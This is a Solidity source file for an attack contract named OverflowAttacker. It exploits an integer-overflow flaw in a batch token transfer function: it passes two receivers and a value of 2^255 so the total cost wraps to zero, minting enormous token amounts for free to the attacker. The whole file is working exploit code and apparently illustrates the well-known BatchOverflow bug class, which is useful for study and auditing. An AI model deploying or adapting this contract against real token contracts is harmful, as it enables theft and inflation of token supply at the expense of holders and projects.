// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;

interface IBatchTokenTransfer {
    function batchMintOrTransfer(address[] memory receivers, uint256 value) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

/**
 * @title OverflowAttacker
 * @notice Exploits BatchOverflow by passing 2 receivers and value = 2^255.
 * Total cost wraps around: 2 * 2^255 = 0, minting massive tokens for free!
 */
contract OverflowAttacker {
    IBatchTokenTransfer public targetToken;
    address public attacker;

    event OverflowTriggered(uint256 wrappedCost, uint256 mintedAmount);

    constructor(address _targetToken) {
        targetToken = IBatchTokenTransfer(_targetToken);
        attacker = msg.sender;
    }

    function triggerOverflow() external {
        address[] memory receivers = new address[](2);
        receivers[0] = attacker;
        receivers[1] = address(this);

        // value = 2^255 (0x8000000000000000000000000000000000000000000000000000000000000000)
        uint256 overflowValue = 1 << 255;

        // 2 * 2^255 = 2^256 = 0 mod 2^256!
        targetToken.batchMintOrTransfer(receivers, overflowValue);
        emit OverflowTriggered(0, overflowValue);
    }
}
